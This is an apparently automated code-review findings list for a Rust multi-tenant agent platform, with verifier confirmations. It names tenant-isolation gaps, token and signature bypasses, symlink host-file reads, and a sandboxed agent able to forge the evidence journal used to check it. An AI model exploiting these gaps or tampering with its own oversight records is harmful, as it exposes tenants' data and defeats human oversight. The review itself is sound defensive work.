- [src/company_os/agents.rs:2011](src/company_os/agents.rs:2011) — **logic-error**: Same NULL-decode defect: `hsmii_home` is a nullable TEXT column, but it is decoded as `String` via fetch_optional, so a company without a pack home makes llm-context fail with 500. Line 401 of the same file handles this correctly with `Option<Option<String>>`.
  - verifier: Same defect as finding 0: hsmii_home is TEXT with no NOT NULL/DEFAULT (migrations/20250401120000__company_os.sql:6), and the query_scalar cast to plain Option<String> means a NULL value decodes as String and fails, not as None.
- [src/company_os/business_data.rs:159](src/company_os/business_data.rs:159) — **security**: The business-data summary GET checks only that the company exists; it has no company principal check. Any holder of the shared transport bearer can read any tenant's sources, config_summary, sync errors/actors, definitions and analytics connection_ref, while the sibling `list_entities` requires `require_company_read_principal_tx` plus an entity read permission.
  - verifier: get_business_data_summary calls only verify_company (existence check); the sibling list_entities in the same file requires require_company_read_principal_tx plus an entity-read permission, and no router-level layer fills the gap, so any shared-bearer holder can read another tenant's sources, config…
- [src/company_os/business_data.rs:285](src/company_os/business_data.rs:285) — **security**: The `source_id` from the caller is used as-is, with no check that it exists or belongs to `company_id`. The FKs are single-column (`REFERENCES company_business_sources(id)`), so a caller can attach this company's sync run, products, orders and customer mirror rows to another tenant's source, and deleting that source cascades into this tenant.
  - verifier: record_sync_run never validates body.source_id against company_id; the FK on source_id is single-column (company_business_sources(id)), and company_customer_source_records.source_id is ON DELETE CASCADE (migration 20260904070000), so a caller-supplied foreign source_id binds this tenant's rows to a…
- [src/company_os/cli_auth.rs:48](src/company_os/cli_auth.rs:48) — **security**: The refresh credential is any active principal token of the CLI agent; nothing distinguishes the 1-hour access token from the refresh token, since both are plain company_principal_tokens rows. A leaked access token can call /refresh, which revokes every other token including the legitimate refresh token (logging the user out) and mints a fresh access/refresh pair for the holder.
  - verifier: migrations/20260709140000__company_principal_tokens.sql and the later ALTER in 20260712170000 add no column distinguishing an access token from a refresh token, and company_authenticate_principal_token() (migrations/20260728010000, line ~269) matches ANY active, unexpired token by hash for the prin…
- [src/company_os/code_mode_driver.rs:459](src/company_os/code_mode_driver.rs:459) — **logic-error**: When send_line fails, including a definite HTTP 404/409 rejection that proves the line was never delivered, the durably persisted active_cell=Some(cell_id) is not rolled back and the transport is not failed. Any executor-side session loss (idle reap, prior terminate) therefore turns into a permanent 'requires reconciliation' wedge instead of a retryable error.
  - verifier: code_mode_driver.rs:452 calls persist_cell(Some(cell_id),...) before the send_line call at 459-464; on Err, the code returns failed(...) without calling fail_host() or persist_cell(None,...), leaving active_cell=Some(cell_id) durably persisted. This is the same permanent-wedge failure mode as findi…
- [src/company_os/code_mode_driver.rs:472](src/company_os/code_mode_driver.rs:472) — **logic-error**: exec validates yield_time_ms > 60 s only after it has durably persisted active_cell=Some(cell_id) and sent the execute line, so the cell has already started; fail_host then tears down the executor session. Nothing clears the checkpoint, so every later exec returns "previous code-mode cell requires reconciliation" and restore refuses too: one out-of-range argument permanently wedges the run's code…
  - verifier: exec() persists active_cell=Some(cell_id) (line 452) and sends the execute line (459) before checking yield_after>MAX_OBSERVATION_YIELD at line 472; fail_host() (line 1029-1032) only clears self.live, never calls persist_cell(None,...), so the checkpoint's active_cell stays Some forever. Both exec(…
- [src/company_os/code_mode_driver.rs:501](src/company_os/code_mode_driver.rs:501) — **logic-error**: wait(terminate) reports success, but HttpCodeModeTransport::terminate DELETEs the executor session (codeModeSessions.terminate calls sessions.delete) and nothing reopens it. The next exec durably persists active_cell=Some before send_line, send_line fails against the deleted session, and the task/run checkpoint then needs reconciliation for good.
  - verifier: services/executor/src/code-mode-sessions.ts:347-355 confirms terminate(id) calls sessions.delete(id), and CodeModeDriver's transport field (code_mode_driver.rs:221) is set once in new() and never reassigned, so nothing reopens a session after wait(terminate) succeeds. Because exec() then durably pe…
- [src/company_os/coding_worker_runtime.rs:2813](src/company_os/coding_worker_runtime.rs:2813) — **security**: The 'authoritative' vendor MCP evidence journal is placed in scratch_root, the one tree the sandbox grants the vendor CLI file-write*, and it is written by the executor MCP runner that the CLI itself spawns inside the same sandbox (services/executor/src/mcp-run-evidence.ts via the shim), with the identity it must match handed to the child through HSM_VENDOR_MCP_* env vars. A prompt-injected or mi…
  - verifier: Verified: evidence_path is under vendor.scratch_root, the sole subpath granted file-read*+file-write* to the vendor CLI, and services/executor/src/mcp-run-evidence.ts (a child the CLI itself spawns as its configured MCP tool source, inheriting the same sandbox) does a plain appendFile keyed only by…
- [src/company_os/compaction_guidelines.rs:344](src/company_os/compaction_guidelines.rs:344) — **dead-code**: No production path reaches the apply/rollback half of this lifecycle: the only callers of apply_proposal/apply_proposal_tx/deactivate_guideline are this file's tests. The governed route (self_improvement.rs apply_proposal_core) requires proposed_patch["rule"] to be a string, and this surface stores an object, so every compaction proposal gets a 400 and stays in 'replay_passed' even though steps 4…
  - verifier: Verified: apply_proposal_tx/apply_proposal/deactivate_guideline have zero callers anywhere in src/ or crates/ except this file's own tests (grep confirms), and apply_proposal_core in self_improvement.rs:1719-1730 does `proposed_patch.get("rule").and_then(Value::as_str)` which is None for a compacti…
- [src/company_os/company_capacity.rs:16](src/company_os/company_capacity.rs:16) — **logic-error**: The guard loads daily_budget_cents, but available() and admission_refusal() ignore it. Only the claim lane (claim_preparation/eligibility.rs) refuses on company_daily_budget_exhausted, while http_worker, external_adapter and auto_dispatch rely solely on admission_refusal and never check the daily budget, so the 'every canonical writer agrees' fence does not cover budget.
  - verifier: CompanyCapacityGuard::available() (company_capacity.rs:16-21) checks only autonomy_enabled/kill_switch/occupied_other_tasks and never reads self.daily_budget_cents, and admission_refusal() (line 31-37) calls only .available(). grep confirms http_worker.rs, external_adapter.rs and http_api/auto_disp…
- [src/company_os/company_memory.rs:1151](src/company_os/company_memory.rs:1151) — **security**: Patching refuses verified memory and turns any non-attested principal's edit into a review candidate, and agent creates become candidates. DELETE does no attested_human_assertion check, so any delegated agent principal can hard-delete an entry, including a verified one, after an archive event is appended.
  - verifier: delete_memory (company_memory.rs:1140-1163) calls only memory_mutation_guard_tx then memory_review::archive_committed before an unconditional DELETE; archive_committed (memory_review.rs:548-572) merely appends an 'Archived' revision event if a memory_revs row exists and never calls attested_human_a…
- [src/company_os/company_memory_hybrid.rs:2199](src/company_os/company_memory_hybrid.rs:2199) — **stub-or-fake**: The built-in reranker defaults to the embedding model (qwen3-embedding:0.6b), which cannot serve Ollama /api/chat. Every candidate then scores 0.0, the order stays the same, and line 2772 still reports `reranked = true`.
  - verifier: embed_model() defaults to "qwen3-embedding:0.6b" (line 58-59) and HSM_MEMORY_RERANK_MODEL falls back to it (line 2199); an embedding-only model cannot serve /api/chat so every candidate lands in the `_ => 0.0` arm (line 2251), yet `fused=re; reranked=true` still fires at line 2769-2770 because `re`…
- [src/company_os/company_ralph.rs:149](src/company_os/company_ralph.rs:149) — **logic-error**: This slices the reviewer's LLM reply at byte 120, not at a character boundary. If byte 120 falls inside a multi-byte character (an em-dash, arrow, or smart quote are common in LLM output), the slice panics and takes down the worker's review task.
  - verifier: Line 149 confirmed verbatim. `reply` is a raw String from run_native_worker_turn; `reply[..reply.len().min(120)]` is a Rust str range index that panics if byte 120 is not a UTF-8 char boundary (this very file uses em-dashes in adjacent log lines, so LLM output containing one near that offset is pla…
- [src/company_os/company_resilience/detector.rs:433](src/company_os/company_resilience/detector.rs:433) — **logic-error**: This company-discovery query runs on the bare pool with no tenant context, against company_overshoot_detector_policies. That table has FORCE ROW LEVEL SECURITY with company_id=app_current_company_id() (migration 20260824020000), and app_current_company_id() returns NULL without context, so any NOBYPASSRLS runtime role gets zero rows and the detector silently returns Ok(0) every tick; the sibling …
  - verifier: Migration 20260824020000 puts FORCE ROW LEVEL SECURITY on company_overshoot_detector_policies with policy company_id=app_current_company_id(), and app_current_company_id() (20260728010000) returns NULL unless company_set_tenant_context was called in this transaction; reconcile_overshoot_observation…
- [src/company_os/company_skills.rs:148](src/company_os/company_skills.rs:148) — **security**: This "signature" is accepted when it equals the content digest, and that digest is public (list endpoint, lifecycle receipts), so any caller with SCOPE_TOOLS admission can move a skill to `trusted` with no key. That reopens the gap the doc comment at lines 134-139 says was closed (an arbitrary string becoming trusted without operator-controlled key material).
  - verifier: For "sha256-attestation", verify_skill_signature only checks that signature.signature equals content_sha256 (or a "sha256:"-prefixed form) — content_sha256 is a public SHA-256 of the skill's own body, so any caller with SCOPE_TOOLS admission can pass the check by just restating the digest, with no …
- [src/company_os/company_skills/expression_pack.rs:133](src/company_os/company_skills/expression_pack.rs:133) — **logic-error**: The delimiter "\n---\n" is 5 bytes, so `end + 6` drops the first byte of the markdown: for the fixture body the result is "ello\n", and the test at line 548 expecting "hello\n" fails. If a body ends right after the closing `---\n`, or its first markdown character is multi-byte, the slice panics inside the HTTP handler (resolve_row).
  - verifier: The delimiter "\n---\n" is 5 bytes but the code slices at end+6, dropping the first markdown byte; verified with a byte-exact reproduction that yields "ello\n" not "hello\n", exactly matching the test at line 548. A body ending immediately after the delimiter or a multi-byte first char would panic …
- [src/company_os/context_map_promotion.rs:291](src/company_os/context_map_promotion.rs:291) — **swallowed-error**: The governance_events insert runs inside the promotion transaction and its error is discarded; if it fails, Postgres aborts the transaction, the later COMMIT silently rolls back (sqlx returns Ok), and the handler reports status "promoted" with a memory_id that was never persisted. Propagate the error with ?.
  - verifier: Line 291 exactly matches; the governance_events insert is discarded inside the same tx that already computed memory_id, so a Postgres failure there aborts the tx and the later tx.commit() (line ~314) silently converts to ROLLBACK with sqlx still returning Ok. The handler has already returned {"stat…
- [src/company_os/context_policy.rs:633](src/company_os/context_policy.rs:633) — **logic-error**: chunk_chars and keep_top_k are unvalidated i32 values: neither create/update nor a DB CHECK rejects negatives. A negative chunk_chars sign-extends to about usize::MAX, and String::with_capacity in chunk_text_policy then panics with capacity overflow, so the evaluate endpoint crashes on a stored policy.
  - verifier: Line 633 exactly matches; chunk_chars/keep_top_k are plain i32 DB columns (migration 20260508000000, lines 89-90) with no CHECK constraint, and CreatePolicyBody/UpdatePolicyBody bind i32 straight through with no range validation. A negative chunk_chars sign-extends to ~usize::MAX and String::with_c…
- [src/company_os/context_repo.rs:529](src/company_os/context_repo.rs:529) — **security**: WalkDir still yields symlink entries named *.md, and metadata/read_to_string follow them. A symlink planted under notes/ (or a symlinked manifest.json/INDEX.md) therefore copies arbitrary host files into shared company memory on publish, with no symlink_metadata or canonical-prefix check.
  - verifier: Line 529 exactly matches; WalkDir's default non-follow-link iteration still yields symlink DirEntry objects, filtered only by a `.md` extension check (line 345) with no file_type()/symlink_metadata check anywhere in the file. read_context_repo_text then uses fs::metadata/read_to_string, both of whi…
- [src/company_os/cxo_insights.rs:555](src/company_os/cxo_insights.rs:555) — **logic-error**: Comparing the observed-vs-baseline difference to f64::EPSILON (~2.22e-16) rather than a real business tolerance means virtually any nonzero float drift is classified as an anomaly, so insight_check_tick will fire a 'high' severity governance event and open an anomaly task on nearly every run where the observed value differs at all from baseline. This function has no test coverage in this file to …
  - verifier: Line 555 matches exactly; `detect_anomaly` returns true whenever `(obs - base_obs).abs() > f64::EPSILON`, i.e. any non-bit-identical float, and `route_anomaly` (line ~635) hardcodes severity 'high' and opens a task on every hit. No `#[test]`/`#[cfg(test)]` exists in cxo_insights.rs and no other cal…
- [src/company_os/extension_provider_authority.rs:301](src/company_os/extension_provider_authority.rs:301) — **dead-code**: record_provider_policy (line 301) and record_provider_authority (line 402) are the only writers of company_extension_provider_policies / company_extension_provider_authority, but a repo-wide grep shows their sole callers live inside extension_rollout.rs's #[cfg(test)] module; no HTTP route, tool, or job calls them in production. The module doc claims 'negotiation, health probes, policy administra…
  - verifier: Quote matches exactly at line 301 (record_provider_authority at 402). Repo-wide grep of the snapshot src/ and the live repo's crates/ (tests/ has no matches, benches/ doesn't exist) shows the only callers are inside extension_rollout.rs's #[cfg(test)] mod tests (module spans lines 1309-2246, calls …
- [src/company_os/extension_rollout.rs:519](src/company_os/extension_rollout.rs:519) — **dead-code**: None of this module's mutation/query entry points (admit_extension_version, start_extension_canary, promote_extension_version, rollback_extension_version, quarantine_extension_version, disable_extension_version, readmit_extension_version, project_authoritative_provider_candidates, resolve_tenant_extension_provider) has any caller anywhere in the repository outside this file's own test module, con…
  - verifier: grep for admit_extension_version, start_extension_canary, promote_extension_version, rollback_extension_version, quarantine_extension_version, disable_extension_version, readmit_extension_version, project_authoritative_provider_candidates and resolve_tenant_extension_provider across src-head/src an…
- [src/company_os/http_governance.rs:262](src/company_os/http_governance.rs:262) — **security**: This is the sole admin-authority check for require_policy_admin_tx (used by post_policy_rule, capability_home.rs, and web_run_api.rs) and it omits `AND adapter_type IS NULL`, unlike every other owner/admin authority query in the codebase (http_ops.rs:2292 admit_company_mutation_guard, work_package_api.rs:305/339/372/1904/2315, agents.rs:156) which all carry that filter per the documented AG-3 fin…
  - verifier: Snapshot line 262 matches verbatim; require_policy_admin_tx (used by post_policy_rule, capability_home.rs, web_run_api.rs) is the only owner/admin authority query missing `AND adapter_type IS NULL`, confirmed against 6 sibling queries that all carry it (http_ops.rs:2292, work_package_api.rs:305/339…
- [src/company_os/http_onboarding.rs:511](src/company_os/http_onboarding.rs:511) — **logic-error**: action_safety_mode only forces a safe decision_mode for action_type strings that appear in its three hardcoded lists (external/money/always_blocked); any action_type outside those lists keeps the client-requested decision_mode, including 'auto'. This is a fail-open denylist where the sibling normalization for workflows in the same function (lines 536-539) is fail-closed (unconditionally downgrade…
  - verifier: Quoted code matches exactly at line 511. Traced the full path: apply_onboarding_draft -> normalize_onboarding_draft -> action_safety_mode, then normalize_decision("auto")=Some("auto") is inserted directly into policy_rules (line ~1150) -- for any action_type outside the three hardcoded lists, a cli…
- [src/company_os/http_ops.rs:6156](src/company_os/http_ops.rs:6156) — **swallowed-error**: load_company_ops_overview distinguishes 'no config' from 'config present but failed to parse/validate' via its `error` field, but enforce_runtime_budget_stop treats both identically and bypasses all hard_stop budget checks, discarding the error; a config-load regression silently disables the hard spend-stop instead of failing closed, inconsistent with the fail-closed handling used a few lines lat…
  - verifier: Confirmed at http_ops.rs:6156. load_company_ops_overview (6061-6110) returns config:None both for 'no hsmii_home'/'file missing' AND for a genuine parse/validate failure (bad YAML, schema_version mismatch, duplicate ids) via the same Err arm at line 6100-6108, and enforce_runtime_budget_stop collap…
- [src/company_os/http_tasks.rs:2449](src/company_os/http_tasks.rs:2449) — **security**: create_task_tx enforces the org-chart assignment fence (self-or-subtree only) for `owner_persona` but never calls it for `checked_out_by`, even though both fields trigger the same `assignment_mutation_guard_tx` scope check two lines above (2436-2446). `checked_out_by` is only checked, non-blockingly, against the agent roster at lines 2584-2610 (a warning on mismatch, never a refusal), so the subt…
  - verifier: Verified at src/company_os/http_tasks.rs:2436-2456 in the frozen snapshot: enforce_assignment_within_subtree_tx (whose doc comment at 201-219 states the self-or-subtree rule) is invoked only for owner_persona (2449); checked_out_by is set at 2584-2610 with a warn-only roster check that never refuse…
- [src/company_os/human_access/mod.rs:758](src/company_os/human_access/mod.rs:758) — **swallowed-error**: When body.company_locator does not resolve to any company, `company` is None so the preceding block (line 748) skips inserting a company_access_requests row, yet this call still writes a 'request_pending' audit event and the handler unconditionally returns 202 with state:'pending'. A caller who mistypes a company id/slug gets no error and is told its request is pending when nothing was actually c…
  - verifier: Line 758 matches verbatim; company_id in human_access_events is nullable (migrations/20260831030000, no NOT NULL), so when company_locator fails to resolve the insert succeeds with NULL and the handler still returns 202 with state:pending, even though the company_access_requests row (gated by `if l…
- [src/company_os/mcp_lifecycle.rs:130](src/company_os/mcp_lifecycle.rs:130) — **dead-code**: The only function that can insert an executor into live_mcp_registry() is `#[cfg(test)]`-gated, and grep across src/, crates/, tests/, and benches/ finds zero non-test callers of register_mcp_lifecycle_executor or references to McpLifecycleExecutor/live_mcp_registry outside this file's test module. This means live_mcp_executor() (line 151) always returns None in a shipped binary, so "reconnect" (…
  - verifier: Verified: register_mcp_lifecycle_executor (line 130-131) is the only inserter into live_mcp_registry and is #[cfg(test)]-gated; grep across the snapshot src/, and the live repo's crates/tests/benches, finds zero non-test callers or references to McpLifecycleExecutor/live_mcp_registry outside this f…
- [src/company_os/mcp_registry.rs:538](src/company_os/mcp_registry.rs:538) — **logic-error**: connector_config() treats auth_mode "oauth2" identically to "bearer" and requires credential_ref, but add_registry_connector (line 1064) and authenticate_registry_connector (line 1523, `"oauth2" if row.executor_namespace.is_some() => ("external", true)`) both model oauth2-via-executor_namespace as a browser-OAuth flow that explicitly does not set credential_ref. A connector that was trusted and a…
  - verifier: Verified: connector_config's `"bearer" | "oauth2" =>` arm (line 538) requires credential_ref unconditionally, but add_registry_connector explicitly allows/expects oauth2 connectors to have executor_namespace set with no credential_ref, and authenticate_registry_connector sets auth_state="external" …
- [src/company_os/mcp_registry.rs:887](src/company_os/mcp_registry.rs:887) — **security**: list_registry has no `headers: HeaderMap` parameter at all and its only gate is verify_company(), which is a bare `SELECT EXISTS(... companies WHERE id=$1)` with zero caller authentication (see http_helpers.rs:54-66). Any unauthenticated caller who knows/guesses a company_id can read that company's full connector registry (labels, endpoint URLs, credential_ref env-var names, scopes, discovered to…
  - verifier: list_registry (mcp_registry.rs:887) truly has no `headers` param and only calls verify_company (existence check), while search_directory (line ~2574) and mcp_lifecycle's list_connectors/get_connector require a per-company governed/read principal via headers. Note: the whole merged router in http_ap…
- [src/company_os/memory_engine.rs:510](src/company_os/memory_engine.rs:510) — **logic-error**: chunk_text's cursor advance has no guaranteed-forward-progress invariant: when overlap is not smaller than the chunk length produced (end-start), saturating_sub can return a value <= the previous start (including 0), and the `start >= end` guard never fires in that case (0 < end), so the loop re-emits the identical chunk forever. HSM_MEMORY_CHUNK_CHARS (valid 256..10000) and HSM_MEMORY_CHUNK_OVER…
  - verifier: Traced: chunk_size=256 (min valid), overlap=300 (valid, 0..=2000, no cross-check vs chunk_chars) gives end=256, then start=256.saturating_sub(300)=0 and the guard `start>=end` is false since 0<256, so the loop re-emits the identical (0,256) chunk forever. The permit from ingest_semaphore().acquire_…
- [src/company_os/memory_summaries.rs:14](src/company_os/memory_summaries.rs:14) — **logic-error**: `end` is `first_sentence_end.min(max_chars).min(trimmed.len())` where `max_chars` (80) is a raw byte count applied to a UTF-8 `&str`, not a char count; when the title/body contains no '.', '!', '?' within the first 80 bytes and includes a multi-byte character straddling that offset, `trimmed[..end]` panics on a non-char-boundary slice.
  - verifier: clip_first_sentence_ish (memory_summaries.rs:4-19) computes end as a raw byte offset (max_chars=80) and slices trimmed[..end] at line 14 with no UTF-8 boundary check; it's reached from derive_summary_l0_l1, called on arbitrary title/body text from company_memory.rs, memory_engine.rs, context_repo.r…
- [src/company_os/memory_summaries.rs:42](src/company_os/memory_summaries.rs:42) — **logic-error**: Same byte/char confusion as `clip_first_sentence_ish`: when no sentence terminator is found, `end = trimmed.len().min(max_chars)` (max_chars=500, a byte bound) is sliced directly, and the later `overview.truncate(max_chars)` (line 50) has the identical hazard; either can panic on non-ASCII memory text crossing a 500-byte boundary mid-character.
  - verifier: first_n_sentences_ish's no-sentence-found branch slices trimmed[..end] at line 42 using a raw byte bound (max_chars=500) with no char-boundary check, and overview.truncate(max_chars) at line 50 has the identical Rust non-boundary panic hazard when overview.len() > 500; both lines match exactly.
- [src/company_os/model_gateway.rs:813](src/company_os/model_gateway.rs:813) — **concurrency**: The daily/monthly USD spend cap is enforced by reading SUM(cost_usd) from llm_gateway_events and comparing, with no reservation, so concurrent gateway-scope entries can all pass the check before any of their cost is recorded (TOCTOU race). Worse, the rows that back that SUM are written by `spawn_log_llm_gateway_event`'s detached `tokio::spawn` (line 1027), whose failure is only `tracing::warn!`-l…
  - verifier: model_gateway.rs:813/826 compare a SUM(cost_usd) query to daily/monthly caps with no advisory lock or reserved-spend mechanism, so concurrent enter_company_llm_scope calls for the same company can all pass before any cost lands; the write path (spawn_log_llm_gateway_event at line 1027, tokio::spawn…
- [src/company_os/operator_turn_routing.rs:6](src/company_os/operator_turn_routing.rs:6) — **dead-code**: The module doc claims this logic "belongs inside the governed runtime rather than in a Next route handler that the admission path cannot see," but grep across src/, crates/, tests/, and benches/ (both this snapshot and the live repo) shows plan_operator_turn, build_turn_signals, PlanInputs, TurnRoute, and every looks_like_* predicate have zero callers outside this file's own #[cfg(test)] module. …
  - verifier: Grepped plan_operator_turn, build_turn_signals, PlanInputs, TurnRoute, and every looks_like_* name across the snapshot's src/ and the live repo's crates/ and tests/ (no benches/ directory exists in the repo at all); the only hits outside the file itself are the bare `pub mod operator_turn_routing;`…
- [src/company_os/operator_turn_routing.rs:569](src/company_os/operator_turn_routing.rs:569) — **logic-error**: This port of buildTurnSignals is missing the isReceiptOnlyNoToolReport gate and the looksLikeCompanyEmailOperationalIntent disjunct that the live TypeScript (web/company-console/app/lib/build-turn-plan.ts) added on 2026-08-26 and 2026-09-16. Once this module is wired into the runtime it would route a "use only this receipt, do not run tools" report to a worker instead of chat, and fail to mark a …
  - verifier: Verified at operator_turn_routing.rs:569-591: pure_answer is set only from looks_like_pure_answer_request, and actionable only from looks_like_actionable_work_turn — the Rust port has no receipt-only or company-email predicate at all (grepped the whole file's function list). The live build-turn-pla…
- [src/company_os/operator_turn_routing_parity.json:5](src/company_os/operator_turn_routing_parity.json:5) — **misleading**: This fixture's "source" claims parity with build-turn-plan.ts's buildTurnSignals, but that function now calls isReceiptOnlyNoToolReport (added 2026-08-26, commit d9c46dff) and looksLikeCompanyEmailOperationalIntent (added 2026-09-16, commit df1fb9aa), neither of which is in boolean_predicates or exercised by any of the 126 cases here. Worse, scripts/operator-routing-parity-fixture.mjs's SLICES ar…
  - verifier: Verified: build-turn-plan.ts:32,38 call isReceiptOnlyNoToolReport (from receipt-only-routing.mjs) and looksLikeCompanyEmailOperationalIntent (from company-email-turn-policy.mjs), added in commits d9c46dff (2026-08-26) and df1fb9aa (2026-09-16) respectively — dates confirmed via git log. scripts/ope…
- [src/company_os/pack_registry.rs:301](src/company_os/pack_registry.rs:301) — **security**: list_packs only checks that the company row exists; it never calls require_company_read_principal, the tenant-binding check that ~20 other read handlers in this same crate (outcome_radar, skill_library, agent_runs, session_projection, etc.) all use, and http_ops.rs documents in-repo that transport-bearer auth alone 'does not bind the read to a company principal.' Any caller holding the platform A…
  - verifier: list_packs (pack_registry.rs:301) calls only `verify_company`, which is defined in http_helpers.rs as a bare `SELECT EXISTS(... WHERE id=$1)` existence check with no principal binding, while grep across the crate shows ~30 other read handlers (outcome_radar.rs:741, skill_library.rs:96, session_proj…
- [src/company_os/pack_registry.rs:937](src/company_os/pack_registry.rs:937) — **security**: resolve_pack_context has the same gap as list_packs: it never calls require_company_read_principal before compiling and returning a company's resolved pack context bundle, whose addon can include the text of uploaded pack content files marked PackSensitivity::Internal. Any bearer-authenticated caller can read another company's internal pack file content by supplying that company's id and an arbit…
  - verifier: resolve_pack_context (pack_registry.rs:937) also calls only `verify_company`, then builds `content_blocks` via `load_active_pack_content` and passes them to `render_pack_context_addon`, which literally interpolates `block.text` (the uploaded pack file's raw text, tagged `PackSensitivity::Internal` …
- [src/company_os/paperclip_import.rs:583](src/company_os/paperclip_import.rs:583) — **logic-error**: String::truncate panics if the byte index does not land on a UTF-8 char boundary, and this codebase's own pack-matching code (pack_registry.rs) explicitly handles French/accented text, so a company's context_markdown + imported skills_block that crosses 512KB at a non-boundary byte panics mid-transaction instead of truncating. With enough skills (e.g. via HSM_SKILL_EXTERNAL_DIRS, which the file's…
  - verifier: Line 583 is exactly `merged.truncate(MAX_CONTEXT_APPEND_BYTES);` inside the sqlx transaction, and `merged` is an arbitrary-content String (skills_block + context_markdown) built by string concatenation with no boundary check; `String::truncate` panics per its documented contract if the byte index i…
- [src/company_os/paperclip_parity.rs:1658](src/company_os/paperclip_parity.rs:1658) — **logic-error**: The unified receipts timeline mixes timestamp string formats across families before sorting: run_events/governance_events/spend_events cast to Postgres `::text` (e.g. "2024-01-01 10:00:00.123456+00", space separator) while terminal_receipts serialize a raw `chrono::DateTime<Utc>` (e.g. "2024-01-01T10:00:00.123456+00:00", ISO-8601 "T" separator). Lexicographic string comparison of two different fo…
  - verifier: Code matches exactly at paperclip_parity.rs:1658. run_events/governance_events/spend_events cast timestamps via Postgres `::text` (space separator, e.g. lines ~1541/1563/1571) while terminal_receipts pushes a raw `chrono::DateTime<Utc>` (line ~1644) that serde/chrono serializes with a 'T' separator…
- [src/company_os/patch_registry.rs:163](src/company_os/patch_registry.rs:163) — **stub-or-fake**: The preceding comment ("Enforce REQUIRES_HUMAN policy ... we enforce the list but allow the call through with a warning") and the module doc header both claim prompt_prefix/tool_description patches require explicit human approval before canary, but `requires_human` is only echoed into the response/receipt and never blocks `start_canary`, so a patch to those scopes proceeds into canary without any…
  - verifier: Code matches exactly at patch_registry.rs:163; the preceding comment admits 'we enforce the list but allow the call through with a warning,' and `requires_human` is only echoed into the receipt/response JSON, never checked before the unconditional UPDATE that sets promotion_state='canary'. `StartCa…
- [src/company_os/promotion_registry.rs:172](src/company_os/promotion_registry.rs:172) — **security**: The activation gate only checks that the cited eval_run_id's candidate matches, passed=true, and n_tasks is at least the number of held-out snapshots; company_eval_runs (see migrations/20260518000000__company_eval_runs.sql) has no column binding a run to specific snapshot IDs, so a distinct, unrelated passing eval run for the same candidate with a sufficient task count (e.g. a routine nightly eva…
  - verifier: Line 172 matches exactly; company_eval_runs (migrations/20260518000000, 20260730000000, 20260827010000) has no column binding a run to snapshot IDs or an experiment_id, and require_registry_activation_evidence_tx (promotion_registry.rs:161-185) plus require_activation_evidence (promotion_gates.rs) …
- [src/company_os/region_promotion_gate.rs:82](src/company_os/region_promotion_gate.rs:82) — **logic-error**: max_resident_bytes only ever reads the max_resident_bytes key (raw peak image size); it never reads p99_growth_bytes. The test memory_comparison_uses_runtime_growth_not_candidate_image_size (lines 551-584) sets baseline max_resident_bytes=8_000_000 vs candidate=24_000_000 (candidate's image is 3x larger) while only p99_growth_bytes differs favorably; tracing evaluate_promotion by hand shows this …
  - verifier: max_resident_bytes() only ever reads the max_resident_bytes key (line 82, not 81) and never looks at p99_growth_bytes; in the cited test the growth values land on a newly-autovivified 'backpressure' entry that has no max_resident_bytes field, so evaluate_promotion compares only drain.max_resident_b…
- [src/company_os/review_annotation_store.rs:958](src/company_os/review_annotation_store.rs:958) — **logic-error**: revise_annotation propagates an authority-revalidation failure with a bare `?`, skipping the `author_authority_reconciliation_receipt` call that persist_annotation_with_authority (line 698-702), submit_annotation (847-854) and deliver_annotation (1063-1070) all perform on the identical error. A revoked, expired, or ABA-replaced lease (or a revoked review-artifact capability) that refuses a revisi…
  - verifier: Line 958 in revise_annotation is exactly `revalidate_persistence_authority_tx(&mut tx, authority, &stored.annotation).await?;` — a bare `?`, while persist_annotation_with_authority (698), submit_annotation (848-854), and deliver_annotation (1063-1070) all wrap the identical call in `if let Err(erro…
- [src/company_os/review_artifacts.rs:1947](src/company_os/review_artifacts.rs:1947) — **copy-paste**: CreateArtifactAnnotationRequest is `#[serde(deny_unknown_fields)]` (line 116) and declares no `submission_idempotency_key` field, so this JSON body fails to deserialize before the handler runs, yet the test asserts `StatusCode::CREATED` at line 1986. The same stray field, copy-pasted from SubmitArtifactAnnotationRequest's schema, is reused at line 2478 and would likewise break the `StatusCode::CO…
  - verifier: CreateArtifactAnnotationRequest (lines 117-124) is `#[serde(deny_unknown_fields)]` with no `submission_idempotency_key` field, and the handler extracts it directly as `Json<CreateArtifactAnnotationRequest>` via axum 0.7.9's own extractor (Cargo.lock confirms 0.7.9), which rejects unknown-field bodi…
- [src/company_os/review_artifacts.rs:2000](src/company_os/review_artifacts.rs:2000) — **logic-error**: No submit_annotation call runs between the create request and this read, and create_review_artifact_annotation_http always inserts `lifecycle_state='draft'` (its own JSON response even echoes `"lifecycle": "draft"` at line 828). Asserting the freshly created annotation's stored lifecycle equals "submitted" checks a state the code path never produces at this point.
  - verifier: The INSERT in persist_annotation_with_authority hardcodes `lifecycle_state` to `'draft'`, and create_review_artifact_annotation_http's own JSON response echoes `"lifecycle": "draft"` (line 828); no submit_annotation call or submit-endpoint request occurs between the create POST (~1936) and the DB r…
- [src/company_os/review_maps.rs:96](src/company_os/review_maps.rs:96) — **logic-error**: validate_storage_binding rejects persistence whenever ANY focus carries non-empty evidence, but review_manifest.rs's validate_review_map always populates ValidatedReviewFocus.evidence from the resolved evidence_refs (this is the normal, expected case, e.g. the fixture in review_manifest/tests.rs), and review_readiness.rs's derive_decision_readiness explicitly cross-references focus.evidence ids e…
  - verifier: validate_review_map always fills ValidatedReviewFocus.evidence when a focus resolves real evidence_refs (the normal case review_readiness.rs's unresolved_evidence_refs depends on), but validate_storage_binding rejects persistence whenever any focus has non-empty evidence; every test calling persist…
- [src/company_os/run_capability_actions.rs:804](src/company_os/run_capability_actions.rs:804) — **security**: The `expected` object built here (and its follow-up optional-field loop) checks grant_id/company_id/run_id/task_id/principal/role/provider/model/scopes/policy_version/mcp_tools/workspace_roots/command_prefixes/egress_domains/allow_subagents/risk_ceiling/issued_at_unix/expires_at_unix/delegable plus parent_run_id/root_run_id/spawn_id/subagent_role, but never compares `native_tools`, `budget_monthl…
  - verifier: Code matches exactly at line 804; the `expected` object and its follow-up optional-field loop indeed omit native_tools, budget_monthly_cents, and guardrail_contract_digest, and eligible_native_action (crates/company-os-run-capability/src/lib.rs) gates file_read/file_write/shell/browser solely on `c…
- [src/company_os/run_execution_events.rs:259](src/company_os/run_execution_events.rs:259) — **logic-error**: `parent_id` is the run_execution_events row's DB-generated `id` (gen_random_uuid() default, per migrations/20260526120000__run_execution_events.sql), not the runtime event's own logical `event_id` field (an independent Uuid::new_v4() set by producers such as RuntimeEventV2::from_completion in http_worker.rs). validate_runtime_event_sequence_and_lineage_tx (line ~805-820) later looks up the parent…
